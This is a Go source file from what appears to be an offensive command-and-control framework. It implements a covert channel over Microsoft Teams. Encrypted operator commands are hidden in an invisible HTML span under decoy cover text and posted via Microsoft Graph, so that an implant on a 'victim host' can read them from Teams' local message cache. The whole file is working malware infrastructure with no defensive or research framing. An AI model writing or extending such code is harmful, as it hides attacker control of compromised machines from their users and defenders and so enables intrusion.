package teamsc2

import (
	"context"
	"fmt"
	"html"
)

// Poster sends an HTML chat message to a Teams chat/thread. It is implemented
// by the controller using the existing Microsoft Graph client
// (pkg/lots.MSGraphBackend.PostChatMessage), so teamsc2 stays transport-
// agnostic and unit-testable with a fake.
type Poster interface {
	PostChatMessage(ctx context.Context, chatID, htmlContent string) error
}

// BuildMessageHTML assembles the Teams message: a visible cover paragraph plus
// an invisible span whose aria-label carries the sealed command. Teams renders
// only the cover text to the user, but caches the full HTML (span included) in
// its local log, where the rascal reads it.
//
// The cover text is HTML-escaped so operator-supplied text can't break the
// markup or inject its own attributes. The sealed payload is base64 (a safe
// attribute-value charset), so it is emitted as-is.
func BuildMessageHTML(cover, sealedPayload string) string {
	return fmt.Sprintf(
		`<p>%s</p><span aria-label="%s" style="display:none"></span>`,
		html.EscapeString(cover), sealedPayload,
	)
}

// Inject seals the command and posts it to the given chat via the Poster.
// psk is the mesh PSK (used to derive the command key); the rascal on the
// victim host derives the same key and decrypts.
func Inject(ctx context.Context, p Poster, chatID, cover string, c Command, psk string) error {
	if chatID == "" {
		return fmt.Errorf("teamsc2: chat id required (run teams-setup first)")
	}
	if cover == "" {
		cover = RandomCoverText()
	}
	sealed, err := EncodeCommand(c, psk)
	if err != nil {
		return fmt.Errorf("teamsc2: seal command: %w", err)
	}
	if err := p.PostChatMessage(ctx, chatID, BuildMessageHTML(cover, sealed)); err != nil {
		return fmt.Errorf("teamsc2: post message: %w", err)
	}
	return nil
}
